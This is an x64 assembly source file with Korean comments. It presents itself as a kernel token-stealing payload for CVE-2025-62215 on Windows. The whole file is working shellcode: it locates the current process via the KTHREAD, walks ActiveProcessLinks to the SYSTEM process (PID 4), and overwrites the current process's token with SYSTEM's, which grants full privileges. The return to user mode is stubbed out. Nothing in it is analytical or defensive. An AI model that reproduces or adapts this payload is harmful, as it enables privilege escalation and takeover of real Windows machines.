; [CVE-2025-62215: Kernel Token Stealing Payload]
; 아키텍처: x64
; 오프셋은 WinDbg 스크립트로 추출한 값을 기준으로 조정 필요

[BITS 64]

start:
    ; 1. 현재 스레드/프로세스 구조체 찾기
    mov rax, [gs:0x188]     ; KTHREAD 구조체 획득 (_KPCR.Prcb.CurrentThread)
    mov rax, [rax + 0xb8]    ; _EPROCESS (현재 프로세스) 획득 (ApcState.Process)
    mov r8, rax             ; 현재 프로세스 주소를 r8에 저장

    ; 2. SYSTEM 프로세스(PID 4) 탐색 시작
    mov r9, [rax + 0x448]    ; ActiveProcessLinks.Flink (프로세스 리스트 시작)
    sub r9, 0x448            ; 구조체 시작 지점으로 보정

find_system_proc:
    mov rdx, [r9 + 0x440]    ; UniqueProcessId 확인
    cmp rdx, 0x04            ; PID가 4(SYSTEM)인가?
    je found_system
    mov r9, [r9 + 0x448]    ; 다음 프로세스로 이동 (ActiveProcessLinks.Flink)
    sub r9, 0x448            ; 다시 보정
    jmp find_system_proc

found_system:
    ; 3. SYSTEM 토큰 복사
    mov rax, [r9 + 0x4b8]    ; SYSTEM 프로세스의 Token 획득
    and al, 0xf0             ; FastReference 비트 마스킹 (하위 4비트 제거)
    mov [r8 + 0x4b8], rax    ; 현재 프로세스의 Token에 SYSTEM 토큰 주입

    ; 4. 유저 모드로 안전하게 복귀 (IRETQ 준비)
    ; 여기서는 단순화를 위해 제어권을 돌려주는 가젯으로 점프하거나
    ; 스택을 복구하고 리턴하는 로직이 추가되어야 함
    ret
